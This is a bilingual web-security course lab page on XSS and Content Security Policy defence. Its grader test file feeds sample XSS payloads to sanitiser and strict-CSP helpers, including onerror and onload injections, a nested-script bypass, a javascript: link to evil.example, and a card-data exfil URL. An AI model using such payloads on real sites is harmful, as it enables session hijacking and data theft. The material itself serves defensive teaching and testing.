<p>Run <code>node --test --test-reporter=spec chay/sec-2-5-lab/03-bo-test-cham-diem.mjs</code>. To grade your own implementation, swap line 18 to <code>} from './my-fix.mjs';</code>.</p>

<pre><code class="language-javascript"><span class="tok-comment">// Save as chay/sec-2-5-lab/03-bo-test-cham-diem.mjs</span>
<span class="tok-comment">// Run: node --test --test-reporter=spec chay/sec-2-5-lab/03-bo-test-cham-diem.mjs</span>
<span class="tok-comment">// Automated 10-point rubric grader for Lab 2 (Chapter 2: XSS &amp; CSP).</span>
import assert from 'node:assert/strict';
import { after, before, describe, it } from 'node:test';
import { DatabaseSync } from 'node:sqlite';

<span class="tok-comment">// To grade YOUR own patch, change './02-loi-giai-va-chuan.mjs' to './my-fix.mjs'</span>
import {
  createStrictCsp,
  evaluateCspAttempt,
  renderAuthorCardAndJsonLdSafe,
  renderMarkdownNoteSafe,
  renderSearchAndCommentsSafe,
  safeHref,
  safeJsonLd,
  sanitizeCspReport,
} from './02-loi-giai-va-chuan.mjs';

describe('Lab 2 — Chapter 2 XSS &amp; CSP Defence in Depth (10/10 Rubric)', () =&gt; {
  let db;

  before(() =&gt; {
    db = new DatabaseSync(':memory:');
    db.exec('CREATE TABLE comments (id INTEGER PRIMARY KEY AUTOINCREMENT, author TEXT, body TEXT);');
    const ins = db.prepare('INSERT INTO comments (author, body) VALUES (?, ?)');
    ins.run('minh_se', 'Use &amp; encode &lt;tags&gt; properly');
    ins.run('attacker_01', '&lt;img src=x onerror=alert("STORED")&gt;');
  });

  after(() =&gt; {
    db.close();
  });

  it('1. Neutralizes Stored &amp; Reflected XSS at render time while keeping raw SQLite data intact', () =&gt; {
    const res = renderSearchAndCommentsSafe(db, {
      rawQuery: '"&gt;&lt;svg onload=alert(1)&gt;',
      rawHash: '',
    });
    assert.ok(!res.searchBanner.includes('&lt;svg'), 'Reflected SVG tag must be encoded');
    assert.ok(res.searchBanner.includes('&amp;quot;&amp;gt;&amp;lt;svg'), 'Encoded entities must appear in banner');
    assert.ok(!res.commentList.includes('&lt;img'), 'Stored img tag must be encoded');
    assert.ok(res.commentList.includes('&amp;lt;img src=x onerror=alert(&amp;quot;STORED&amp;quot;)&amp;gt;'));

    <span class="tok-comment">// Verify raw DB text is NOT double-encoded in storage</span>
    const storedRow = db.prepare('SELECT body FROM comments WHERE author = ?').get('minh_se');
    assert.equal(storedRow.body, 'Use &amp; encode &lt;tags&gt; properly');
  });

  it('2. Models safe textContent sink for location.hash and verifies escaped preview (no live HTML)', () =&gt; {
    const res = renderSearchAndCommentsSafe(db, {
      rawQuery: '',
      rawHash: '#%3Cimg%20src=x%20onerror=alert(1)%3E',
    });
    <span class="tok-comment">// Node.js simulation: checks exact escaped preview; in a real browser use el.textContent = decodeURIComponent(location.hash.slice(1))</span>
    assert.equal(res.domNoticeTextNode.sink, 'textContent');
    assert.equal(res.domNoticeTextNode.text, '&lt;img src=x onerror=alert(1)&gt;');
    assert.equal(
      res.domNoticeTextNode.renderedHtmlPreview,
      '&lt;div id="notice"&gt;&amp;lt;img src=x onerror=alert(1)&amp;gt;&lt;/div&gt;'
    );
    assert.ok(!res.domNoticeTextNode.renderedHtmlPreview.includes('&lt;img'));
  });

  it('3. safeHref blocks javascript:, obfuscated C0/tab tricks, data:, // and /&#92;&#92; while allowing safe URLs', () =&gt; {
    assert.equal(safeHref('javascript:alert(1)'), '#');
    assert.equal(safeHref(' &#92;u0000&#92;tJaVa&#92;nScRiPt:alert(1)'), '#');
    assert.equal(safeHref('data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;'), '#');
    assert.equal(safeHref('//evil.example/phish'), '#');
    assert.equal(safeHref('/&#92;&#92;evil.example/phish'), '#');
    assert.equal(safeHref('https://owasp.org/Top10/2025/'), 'https://owasp.org/Top10/2025/');
    assert.equal(safeHref('mailto:security@campus.local'), 'mailto:security@campus.local');
    assert.equal(safeHref('/notes/42'), '/notes/42');
  });

  it('4. Blocks dangerous prop spreading and adds rel="noopener noreferrer" to external author links', () =&gt; {
    const res = renderAuthorCardAndJsonLdSafe(
      { name: 'An &lt;script&gt;', website: 'https://github.com/an-se' },
      {
        className: 'bio-link',
        onClick: 'steal()',
        dangerouslySetInnerHTML: { __html: '&lt;img src=x onerror=alert(1)&gt;' },
        __proto__: { polluted: true },
      },
      { title: 'Note' }
    );
    assert.ok(res.linkHtml.includes('class="bio-link"'));
    assert.ok(res.linkHtml.includes('rel="noopener noreferrer"'));
    assert.ok(!res.linkHtml.includes('onClick') &amp;&amp; !res.linkHtml.includes('steal()'));
    assert.ok(!res.linkHtml.includes('dangerouslySetInnerHTML'));
    assert.ok(!res.linkHtml.includes('&lt;script&gt;'));
  });

  it('5. Escapes SSR JSON-LD against &lt;/script&gt; breakout while remaining valid JSON', () =&gt; {
    const payload = {
      title: 'Note',
      author: '&lt;/script&gt;&lt;img src=x onerror=alert(1)&gt;&amp;&#92;u2028&#92;u2029',
    };
    const serialized = safeJsonLd(payload);
    assert.ok(!serialized.includes('&lt;/script&gt;'));
    assert.ok(!serialized.includes('&lt;') &amp;&amp; !serialized.includes('&gt;') &amp;&amp; !serialized.includes('&amp;'));
    assert.ok(serialized.includes('&#92;&#92;u003c/script&#92;&#92;u003e'));
    <span class="tok-comment">// Must still parse back identically to original object</span>
    assert.deepEqual(JSON.parse(serialized), payload);
  });

  it('6. Markdown -&gt; allowlist sanitise blocks script/event/javascript: links while keeping safe formatting', () =&gt; {
    const md = [
      '**Bold** and *italic* and &#96;code&#96;',
      '&lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;alert("NESTED_BYPASS")&lt;/scr&lt;script&gt;&lt;/script&gt;ipt&gt;',
      '&lt;img src=x onerror=alert(1)&gt;',
      '&lt;details open ontoggle=alert(1)&gt;hi&lt;/details&gt;',
      '[Phish](javascript:document.location="https://evil.example/phish")',
      '[OWASP](https://owasp.org/)',
    ].join('&#92;n');
    const clean = renderMarkdownNoteSafe(md);
    assert.ok(clean.includes('&lt;strong&gt;Bold&lt;/strong&gt;'));
    assert.ok(clean.includes('&lt;em&gt;italic&lt;/em&gt;'));
    assert.ok(clean.includes('&lt;code&gt;code&lt;/code&gt;'));
    assert.ok(clean.includes('&lt;a href="https://owasp.org/" rel="noopener noreferrer ugc nofollow"&gt;OWASP&lt;/a&gt;'));
    assert.ok(!clean.includes('&lt;script'));
    assert.ok(!clean.includes('&lt;img'));
    assert.ok(!clean.includes('ontoggle'));
    assert.ok(!clean.includes('javascript:'));
  });

  it('7. Prevents DOM Clobbering by stripping id/name attributes and applies no post-sanitise mutation', () =&gt; {
    const dirty = '&lt;a id="APP_CONFIG" name="config" href="https://owasp.org/" onclick="evil()"&gt;cfg&lt;/a&gt; {{BADGE}}';
    const clean = renderMarkdownNoteSafe(dirty);
    assert.ok(!clean.includes('id='), 'id attribute must be stripped to block DOM Clobbering');
    assert.ok(!clean.includes('name='), 'name attribute must be stripped to block DOM Clobbering');
    assert.ok(!clean.includes('onclick'), 'event handler must be stripped');
    assert.ok(!clean.includes('&lt;img'), 'placeholder must NOT be expanded into HTML after sanitise');
    assert.ok(clean.includes('{{BADGE}}'));
  });

  it('8. Strict CSP generates unique 128-bit nonces and enforces core hardening directives', () =&gt; {
    const csp1 = createStrictCsp();
    const csp2 = createStrictCsp();
    assert.equal(csp1.headerName, 'Content-Security-Policy');
    assert.notEqual(csp1.nonce, csp2.nonce, 'Every request must receive a fresh nonce');
    assert.equal(Buffer.from(csp1.nonce, 'base64').length, 16, 'Nonce must be 128 bits (16 bytes)');
    assert.ok(csp1.headerValue.includes(&#96;script-src 'nonce-&#36;{csp1.nonce}' 'strict-dynamic'&#96;));
    assert.ok(csp1.headerValue.includes("object-src 'none'"));
    assert.ok(csp1.headerValue.includes("base-uri 'none'"));
    assert.ok(csp1.headerValue.includes("frame-ancestors 'none'"));
    assert.ok(csp1.headerValue.includes("connect-src 'self'"));
    assert.ok(!csp1.headerValue.includes("'unsafe-inline'"));
    assert.ok(!csp1.headerValue.includes("'unsafe-eval'"));
  });

  it('9. Strict CSP allows valid nonced scripts while blocking inline XSS, JSONP host bypass, &lt;base&gt; and exfil', () =&gt; {
    const { headerValue, nonce } = createStrictCsp();
    assert.equal(evaluateCspAttempt(headerValue, { kind: 'inline-script', nonce }).allowed, true);
    assert.equal(evaluateCspAttempt(headerValue, { kind: 'inline-script' }).allowed, false);
    assert.equal(
      evaluateCspAttempt(headerValue, { kind: 'external-script', origin: 'https://cdn.example' }).allowed,
      false
    );
    assert.equal(
      evaluateCspAttempt(headerValue, {
        kind: 'external-script',
        origin: 'https://cdn.example',
        createdByTrustedScript: true,
      }).allowed,
      true
    );
    assert.equal(evaluateCspAttempt(headerValue, { kind: 'base-tag' }).allowed, false);
    assert.equal(evaluateCspAttempt(headerValue, { kind: 'object' }).allowed, false);
    assert.equal(
      evaluateCspAttempt(headerValue, { kind: 'connect', origin: 'https://baways.example', sameOrigin: false }).allowed,
      false
    );
    assert.equal(
      evaluateCspAttempt(headerValue, { kind: 'connect', origin: 'https://campusnotes.local', sameOrigin: true }).allowed,
      true
    );
  });

  it('10. Report-Only mode emits safe header and CSP report sanitiser drops extension noise &amp; strips URL tokens', () =&gt; {
    const ro = createStrictCsp({ reportOnly: true, reportEndpoint: '/api/csp-report' });
    assert.equal(ro.headerName, 'Content-Security-Policy-Report-Only');
    assert.ok(ro.headerValue.includes('report-uri /api/csp-report'));

    const noisy = sanitizeCspReport({
      'csp-report': {
        'document-uri': 'https://campusnotes.local/notes',
        'blocked-uri': 'chrome-extension://abcdef/inject.js',
        'violated-directive': 'script-src',
      },
    });
    assert.equal(noisy, null, 'Browser extension noise must be filtered out');

    const cleaned = sanitizeCspReport({
      'csp-report': {
        'document-uri': 'https://campusnotes.local/reset?token=super_secret_jwt_123#frag',
        'blocked-uri': 'https://baways.example/collect?card=4111',
        'violated-directive': 'connect-src',
        'script-sample': 'fetch("https://baways.example")',
      },
    });
    assert.equal(cleaned.documentUri, 'https://campusnotes.local/reset');
    assert.equal(cleaned.blockedUri, 'https://baways.example/collect');
    assert.ok(!cleaned.documentUri.includes('super_secret_jwt_123'));
  });
});</code></pre>

<div class="out">▶ Lab 2 — Chapter 2 XSS &amp; CSP Defence in Depth (10/10 Rubric)
  ✔ 1. Neutralizes Stored &amp; Reflected XSS at render time while keeping raw SQLite data intact (0.67275ms)
  ✔ 2. Models safe textContent sink for location.hash and verifies escaped preview (no live HTML) (0.396791ms)
  ✔ 3. safeHref blocks javascript:, obfuscated C0/tab tricks, data:, // and /&#92; while allowing safe URLs (0.372667ms)
  ✔ 4. Blocks dangerous prop spreading and adds rel="noopener noreferrer" to external author links (0.198292ms)
  ✔ 5. Escapes SSR JSON-LD against &lt;/script&gt; breakout while remaining valid JSON (0.478875ms)
  ✔ 6. Markdown -&gt; allowlist sanitise blocks script/event/javascript: links while keeping safe formatting (0.527583ms)
  ✔ 7. Prevents DOM Clobbering by stripping id/name attributes and applies no post-sanitise mutation (0.098667ms)
  ✔ 8. Strict CSP generates unique 128-bit nonces and enforces core hardening directives (0.330125ms)
  ✔ 9. Strict CSP allows valid nonced scripts while blocking inline XSS, JSONP host bypass, &lt;base&gt; and exfil (0.318375ms)
  ✔ 10. Report-Only mode emits safe header and CSP report sanitiser drops extension noise &amp; strips URL tokens (0.204375ms)
✔ Lab 2 — Chapter 2 XSS &amp; CSP Defence in Depth (10/10 Rubric) (5.443709ms)
ℹ tests 10
ℹ suites 1
ℹ pass 10
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 124.88</div>

<h3>🚀 Stretch challenges (for learners who want to push further)</h3>
<ul>
  <li><strong>Challenge 1 — Hash-based Strict CSP for static/SSG pages:</strong> extend <code>createStrictCsp</code> and <code>evaluateCspAttempt</code> to compute <code>sha256-...</code> hashes with <code>crypto.createHash('sha256').update(scriptBody).digest('base64')</code> so cached static pages (which cannot rotate nonces per request) still enforce Strict CSP without <code>'unsafe-inline'</code>.</li>
  <li><strong>Challenge 2 — Live local browser test on any free local port (for example <code>127.0.0.1:18525</code>):</strong> wrap <code>renderSearchAndCommentsSafe</code> and <code>createStrictCsp</code> inside a tiny <code>node:http</code> server listening on any free local port (for example <code>127.0.0.1:18525</code>), open it in Chrome DevTools, inspect the <code>Content-Security-Policy</code> response header, and watch Chrome block an injected script and POST a real JSON report to <code>/api/csp-report</code> (with a 16 KB body limit and rate limit).</li>
  <li><strong>Challenge 3 — Real DOMPurify + Trusted Types in Next.js:</strong> in a Next.js App Router sandbox (<a href="/courses/nextjs">Next.js course</a>), wire <code>isomorphic-dompurify</code> inside a shared <code>lib/sanitize.ts</code> module, create a custom <code>dompurify-policy</code> Trusted Types policy via <code>trustedTypes.createPolicy('dompurify-policy', { createHTML: (s) =&gt; DOMPurify.sanitize(s, { RETURN_TRUSTED_TYPE: false }) })</code> — matching the exact <code>trusted-types dompurify-policy</code> directive emitted by <code>createStrictCsp</code> — and confirm Chrome enforces <code>require-trusted-types-for 'script'</code>.</li>
</ul>

<h3>🛠 Project Milestone 2 — XSS &amp; Strict CSP Shield for your course-long project</h3>
<p>Now apply all four lessons of Chapter 2 directly to the course-long project topic you registered in <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Start here (1/2)</a> and <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3</a>. You will build a four-layer <strong>XSS &amp; CSP Shield</strong> inside your repository and document it alongside your Milestone 1 work.</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Shield 1 · Context Encoding &amp; DOM</span><span class="lz-v">Audit every template, email/HTML view, and client DOM sink: zero raw <code>innerHTML</code>/<code>document.write</code> with untrusted data, raw clean text in the database, and context-aware encoding at render time.</span></div>
  <div class="lz-layer"><span class="lz-k">Shield 2 · React / Next.js Guardrails</span><span class="lz-v">Centralize a shared <code>safeHref()</code> for every user-supplied link/redirect, ban unfiltered <code>{...props}</code> from API responses, escape SSR JSON-LD (<code>&lt;</code> → <code>&#92;u003c</code>), and enable ESLint <code>react/no-danger</code> + <code>no-script-url</code>.</span></div>
  <div class="lz-layer"><span class="lz-k">Shield 3 · Production Sanitiser</span><span class="lz-v">If your app accepts Markdown or rich HTML, render Markdown first, then run <strong>DOMPurify</strong> / <strong>sanitize-html</strong> (or <strong>OWASP Java HTML Sanitizer</strong>) with a strict allowlist, <code>ALLOW_DATA_ATTR: false</code>, <code>SANITIZE_NAMED_PROPS: true</code> (auto-prefixes <code>id</code>/<code>name</code> with <code>user-content-</code>) or <code>FORBID_ATTR: ['id', 'name']</code> if you want to strip them outright (like our lab helper does), and zero post-sanitise mutations.</span></div>
  <div class="lz-layer"><span class="lz-k">Shield 4 · Strict CSP &amp; Regression Tests</span><span class="lz-v">Ship a per-request 128-bit nonce Strict CSP (starting in <code>Report-Only</code> with a hardened <code>/api/csp-report</code> endpoint, then moving to Enforce) plus automated XSS/CSP regression tests (<a href="/courses/testing">Testing course</a>).</span></div>
</div>

<h4>What Milestone 2 means for each suggested project topic</h4>
<table>
  <thead>
    <tr><th>#</th><th>Course project topic</th><th>Concrete Milestone 2 hardening deliverables</th></tr>
  </thead>
  <tbody>
    <tr><td>1</td><td><strong>LabFlow — Campus Lab &amp; Equipment Booking API</strong></td><td>Encode booking notes and room descriptions at render time; validate instructor website/manual URLs with <code>safeHref()</code>; lock down admin dashboard views against Blind Stored XSS; add Strict CSP + <code>Report-Only</code> soak on the booking frontend.</td></tr>
    <tr><td>2</td><td><strong>MiniLMS — Course Store &amp; Homework Submission Portal</strong></td><td>Sanitise course syllabus Markdown/HTML via <code>DOMPurify</code> / <code>sanitize-html</code> (render first, then allowlist); escape SSR JSON-LD course cards; block <code>javascript:</code> in resource links; enforce Strict CSP with nonce across lesson pages.</td></tr>
    <tr><td>3</td><td><strong>CampusWallet — Internal Points &amp; Canteen Payment Sandbox</strong></td><td>Zero <code>dangerouslySetInnerHTML</code> on transfer memos and merchant receipts; lock <code>connect-src 'self'</code> and <code>form-action 'self'</code> to stop payment-page skimming/exfiltration; audit every script on checkout pages (self-host or SRI) + Strict CSP.</td></tr>
    <tr><td>4</td><td><strong>StudyHub — Student Q&amp;A &amp; Markdown Notes Network</strong></td><td>Full Markdown → <code>DOMPurify</code> / <code>sanitize-html</code> allowlist pipeline with <code>rel="noopener noreferrer ugc nofollow"</code>; block DOM Clobbering with <code>SANITIZE_NAMED_PROPS: true</code> (auto-prefixes <code>id</code>/<code>name</code> with <code>user-content-</code>) or <code>FORBID_ATTR: ['id', 'name']</code> to strip them outright; store raw <code>body_md</code> separately from cached clean HTML; Strict CSP + Trusted Types.</td></tr>
    <tr><td>5</td><td><strong>ClinicDesk — Small Clinic Appointment &amp; Patient Records Portal</strong></td><td>Protect doctor/receptionist portals against Blind Stored XSS from patient appointment notes; ban raw <code>innerHTML</code> in search/filter UI; enforce strict <code>connect-src 'self'</code> and <code>frame-ancestors 'none'</code> via Strict CSP to protect sensitive patient data.</td></tr>
    <tr><td>6</td><td><strong>TeamVault — Group Project File &amp; Link Sharing Hub</strong></td><td>Validate every shared external link with <code>safeHref()</code> (blocking <code>javascript:</code>, <code>data:</code>, <code>//</code>, <code>/&#92;</code>); sanitise Markdown README previews; ensure uploaded HTML/SVG previews are never served inline as active content; deploy Strict CSP + report sanitiser.</td></tr>
    <tr><td>7</td><td><strong>Custom topic (your own choice)</strong></td><td>Audit at least 1 plain-text render view, 1 user URL/JSON-LD or React escape hatch, 1 rich-text/Markdown surface (or document why your app accepts plain text only), and 1 CSP middleware/header; document all results in <code>docs/milestone-2-xss-csp.md</code>.</td></tr>
  </tbody>
</table>
<p><strong>What is Blind Stored XSS?</strong> (mentioned in <em>LabFlow</em> and <em>ClinicDesk</em> above): the malicious payload is saved in the database — for example inside a room-booking note or patient symptom form — and only fires later when an admin or staff member opens an internal dashboard, so the attacker never sees the result immediately. Security testers verify it with an out-of-band callback collector such as Burp Collaborator or XSS Hunter — <strong>only ever run those callback tests against your own local lab environment</strong>.</p>

<h4>Deliverables &amp; Milestone 2 completion check</h4>
<div class="callout ok">
  <p><strong>🎯 Done when (Milestone 2):</strong></p>
  <ul>
    <li>Your repository has a commit or tag (for example <code>milestone-2-xss-csp</code>) containing your shared <code>safeHref</code>/sanitisation helpers, ESLint/security lint guardrails, and Strict CSP middleware.</li>
    <li>CI fails automatically whenever a new <code>dangerouslySetInnerHTML</code> or <code>href="javascript:"</code> is introduced (enforced via ESLint <code>react/no-danger</code> and <code>no-script-url</code>, or an equivalent static lint check for your backend template engine).</li>
    <li><code>docs/milestone-2-xss-csp.md</code> documents: (a) your XSS surface audit (plain text, URLs, Markdown/HTML, JSON-LD), (b) before/after exploit proofs run locally, and (c) your CSP policy + <code>Report-Only</code> rollout plan.</li>
    <li>Your automated regression test suite runs locally with <strong>0 failures</strong>, covering Stored/Reflected/DOM XSS, <code>safeHref</code> protocol bypasses, JSON-LD breakout, Markdown sanitisation, and Strict CSP header verification.</li>
  </ul>
</div>
<p>When you finish Milestone 2, take <a href="/courses/web-security/learn?lessonSlug=sec-2-6-quiz">Quiz 2.6 (Chapter 2 check)</a> to test your reflexes on 8 realistic XSS and CSP scenarios before moving to <a href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">Chapter 3 — Broken access control (IDOR / BOLA)</a>.</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
  <ol>
    <li>Run <code>node chay/sec-2-5-lab/01-starter-lo-hong.mjs</code> on your machine and confirm all four exploit sections (<code>[1]</code> through <code>[4]</code>) reproduce cleanly, including the reassembled <code>&lt;script&gt;alert("NESTED_BYPASS")&lt;/script&gt;</code>.</li>
    <li>Create <code>chay/sec-2-5-lab/my-fix.mjs</code> using the 8-function starter skeleton in Requirement 6 above (showing all signatures and return shapes expected by the grader): <code>renderSearchAndCommentsSafe</code>, <code>safeHref</code>, <code>safeJsonLd</code>, <code>renderAuthorCardAndJsonLdSafe</code>, <code>renderMarkdownNoteSafe</code>, <code>createStrictCsp</code>, <code>evaluateCspAttempt</code>, and <code>sanitizeCspReport</code> — try implementing them before peeking at <code>02-loi-giai-va-chuan.mjs</code>.</li>
    <li>Run <code>node --test --test-reporter=spec chay/sec-2-5-lab/03-bo-test-cham-diem.mjs</code> against the reference solution, then change line 18 of <code>03-bo-test-cham-diem.mjs</code> to <code>} from './my-fix.mjs';</code> and re-run to verify <strong>10/10</strong> passing tests on your own code.</li>
    <li>Prove your regression suite actually catches regressions: in <code>02-loi-giai-va-chuan.mjs</code>, temporarily comment out the single line <code>.replaceAll('&lt;', '&#92;&#92;u003c')</code> inside <code>safeJsonLd</code> and re-run <code>03-bo-test-cham-diem.mjs</code>. Confirm that Test #5 turns <strong>red</strong> (<code>pass 9, fail 1</code>) while the other 9 tests remain green, then restore the line so all 10 tests pass again.</li>
  </ol>
  <p><strong>Done when:</strong> you have seen all four starter XSS/CSP chains fire in <code>01-starter-lo-hong.mjs</code>, watched Test #5 catch the JSON-LD regression when <code>.replaceAll('&lt;', '&#92;&#92;u003c')</code> is disabled, and finished with <code>tests 10, pass 10, fail 0</code> on <code>03-bo-test-cham-diem.mjs</code>.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Context-aware output encoding</span><span class="v">Encoding special characters specifically for the output context (HTML text, quoted attribute, JSON-LD script) at render time while keeping raw data intact in storage.</span></div>
  <div class="kv"><span class="k">Session Riding</span><span class="v">Using injected JavaScript inside the victim's browser to make authenticated API calls with the browser's own cookies — bypassing <code>HttpOnly</code> without ever reading <code>document.cookie</code>.</span></div>
  <div class="kv"><span class="k">URL protocol allowlist</span><span class="v">Normalizing control characters and whitespace before accepting only explicit safe schemes (<code>https:</code>, <code>http:</code>, <code>mailto:</code>) or single-slash relative paths (blocking <code>//</code> and <code>/&#92;</code>).</span></div>
  <div class="kv"><span class="k">JSON-LD breakout</span><span class="v">Injecting <code>&lt;/script&gt;</code> inside JSON embedded in an SSR <code>&lt;script type="application/ld+json"&gt;</code> tag unless <code>&lt;</code> is escaped as <code>&#92;u003c</code>.</span></div>
  <div class="kv"><span class="k">DOM Clobbering</span><span class="v">Injecting harmless-looking HTML elements with <code>id</code> or <code>name</code> attributes (like <code>&lt;a id="APP_CONFIG"&gt;</code>) to overwrite globals on <code>window</code> — blocked by DOMPurify's <code>SANITIZE_NAMED_PROPS: true</code> (prefixes with <code>user-content-</code>) or <code>FORBID_ATTR: ['id', 'name']</code> (strips completely, as in our lab helper).</span></div>
  <div class="kv"><span class="k">Strict CSP (Nonce + 'strict-dynamic')</span><span class="v">A Content Security Policy that trusts scripts via a fresh 128-bit cryptographic nonce per request instead of fragile domain allowlists, paired with <code>object-src 'none'</code> and <code>base-uri 'none'</code>.</span></div>
  <div class="kv"><span class="k">Report-Only rollout</span><span class="v">Deploying <code>Content-Security-Policy-Report-Only</code> first to collect and triage real violation reports (filtering extension noise and stripping URL tokens) before switching to Enforce.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>Parameterized SQL queries stop SQL injection, not Stored XSS — every untrusted string still needs context-aware encoding at render time and safe DOM text sinks (<code>textContent</code>) in client scripts.</li>
  <li>React and Next.js auto-escape plain JSX text, but you still own every escape hatch: validate URLs with a protocol allowlist (blocking obfuscated <code>javascript:</code>, <code>data:</code>, <code>//</code>, and <code>/&#92;</code>), allowlist spread props, and escape <code>&lt;</code> in SSR JSON-LD.</li>
  <li>Regex HTML filters fail against nested tags and non-script event handlers; always render Markdown to HTML first, sanitise with a production allowlist library (<code>DOMPurify</code> / <code>sanitize-html</code>), neutralize DOM Clobbering (<code>SANITIZE_NAMED_PROPS: true</code> to prefix <code>id</code>/<code>name</code> with <code>user-content-</code>, or <code>FORBID_ATTR: ['id', 'name']</code> to strip them), and never mutate HTML after sanitising.</li>
  <li>Strict CSP with a fresh 128-bit per-request nonce, <code>'strict-dynamic'</code>, <code>object-src 'none'</code>, <code>base-uri 'none'</code>, and <code>connect-src 'self'</code> provides a real second line of defence when an XSS bug slips through.</li>
  <li>Roll out CSP safely using <code>Content-Security-Policy-Report-Only</code>, filter browser-extension noise, and scrub sensitive query tokens from violation reports before logging.</li>
  <li>Completing Project Milestone 2 locks all four Chapter 2 shields into your own repository before you take <a href="/courses/web-security/learn?lessonSlug=sec-2-6-quiz">Quiz 2.6</a> and enter <a href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">Chapter 3 (Broken access control)</a>.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Cross-Site Scripting Prevention Cheat Sheet</span><span class="lc-sub">Authoritative reference for context-aware output encoding, URL validation, safe DOM APIs, and HTML sanitisation.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Content Security Policy Cheat Sheet</span><span class="lc-sub">Practical templates for nonce-based Strict CSP, 'strict-dynamic', Trusted Types, and Report-Only rollouts.</span></span>
</a>
<a class="link-card" href="https://github.com/cure53/DOMPurify" target="_blank" rel="noopener">
  <span class="lc-ico">🧹</span>
  <span class="lc-body"><span class="lc-title">DOMPurify (Cure53) — Official Repository &amp; Docs</span><span class="lc-sub">Production-grade HTML/SVG/MathML sanitiser with mXSS hardening, SANITIZE_NAMED_PROPS, and Trusted Types hooks.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/cross-site-scripting" target="_blank" rel="noopener">
  <span class="lc-ico">🔬</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — Cross-site scripting</span><span class="lc-sub">Interactive labs covering Stored, Reflected, and DOM XSS, context breakouts, and CSP bypasses.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-2-6-quiz">
  <span class="lc-ico">📝</span>
  <span class="lc-body"><span class="lc-title">Next: Lesson 2.6 — Chapter 2 Quiz (8 questions)</span><span class="lc-sub">Test your Chapter 2 instincts across 8 realistic XSS, React/Next.js, sanitisation, and CSP scenarios before Chapter 3.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 2 · Bài 2.5 · Lab &amp; Mốc dự án 2</span>
<h2>Phá, vá và khoá chặt ứng dụng web dính 4 lỗ hổng XSS — rồi dựng lá chắn XSS &amp; CSP cho dự án của chính bạn</h2>
<p class="lead">Qua <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1</a> đến <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>, bạn đã lần lượt học Stored/Reflected/DOM XSS, các cửa thoát hiểm của React và Next.js, cách làm sạch HTML/Markdown và chính sách bảo mật nội dung Strict CSP (Content Security Policy — Chính sách Bảo mật Nội dung) ở từng bài riêng lẻ. Trong codebase đi làm thật, bốn bề mặt đó nằm ngay sát nhau trên cùng một trang web. Trong bài lab này, bạn sẽ chạy ứng dụng Node.js cố ý cài lỗ hổng cục bộ (<strong>CampusNotes</strong>), tự tay tái hiện 4 chuỗi khai thác XSS ngay trên máy mình, vá tận gốc từng nguyên nhân, tự chấm bằng bộ test 10 điểm và hoàn thành <strong>Mốc dự án 2</strong> cho chính đề tài xuyên suốt bạn đã chọn ở bài <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Bắt đầu tại đây (1/2)</a>.</p>

<div class="callout warn"><strong>Ranh giới đạo đức &amp; phạm vi OWASP:</strong> mọi màn khai thác và test hồi quy trong bài lab này chỉ chạy hoàn toàn bên trong tiến trình Node.js cục bộ và cơ sở dữ liệu SQLite nằm trong bộ nhớ (in-memory) trên chính máy của bạn — tuyệt đối không thử trên website thật hay bất kỳ địa chỉ nào ngoài <code>127.0.0.1</code> theo luật chơi của <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Bài 0.1</a>. Bài lab tổng hợp trực tiếp <strong>A05:2025 Injection</strong> (trước là <strong>A03:2021</strong>, gồm <strong>CWE-79</strong> Cross-site Scripting — chèn mã kịch bản chéo trang) và <strong>A02:2025 Security Misconfiguration</strong> (trước là <strong>A05:2021</strong>, gồm cấu hình header CSP lỏng lẻo).</div>

<h3>Bối cảnh &amp; phiếu việc thật: tăng cứng CampusNotes trước giờ mở bản thử nghiệm cho sinh viên</h3>
<p>Hãy hình dung tình huống quen thuộc ở đồ án nhóm SWP391 hoặc kỳ thực tập OJT: nhóm bạn vừa code xong <strong>CampusNotes</strong> — cổng chia sẻ ghi chú môn học và hỏi đáp cho sinh viên, hỗ trợ tìm bài viết, bình luận, hiển thị thẻ tác giả kèm link mạng xã hội và dữ liệu SEO dựng sẵn trên máy chủ (SSR — Server-Side Rendering), đồng thời cho sinh viên viết tóm tắt bài học bằng Markdown. Buổi chạy thử chức năng trôi chảy, sáng thứ Hai sẽ mở cho cả khoá dùng. Nhưng khi rà soát bảo mật trước giờ ra mắt (pre-release security review), tech lead mở ngay một phiếu việc (ticket) mức ưu tiên cao vì bốn cánh cửa XSS — kèm một header CSP yếu không chặn nổi cửa nào — đang mở toang trên cùng một trang.</p>
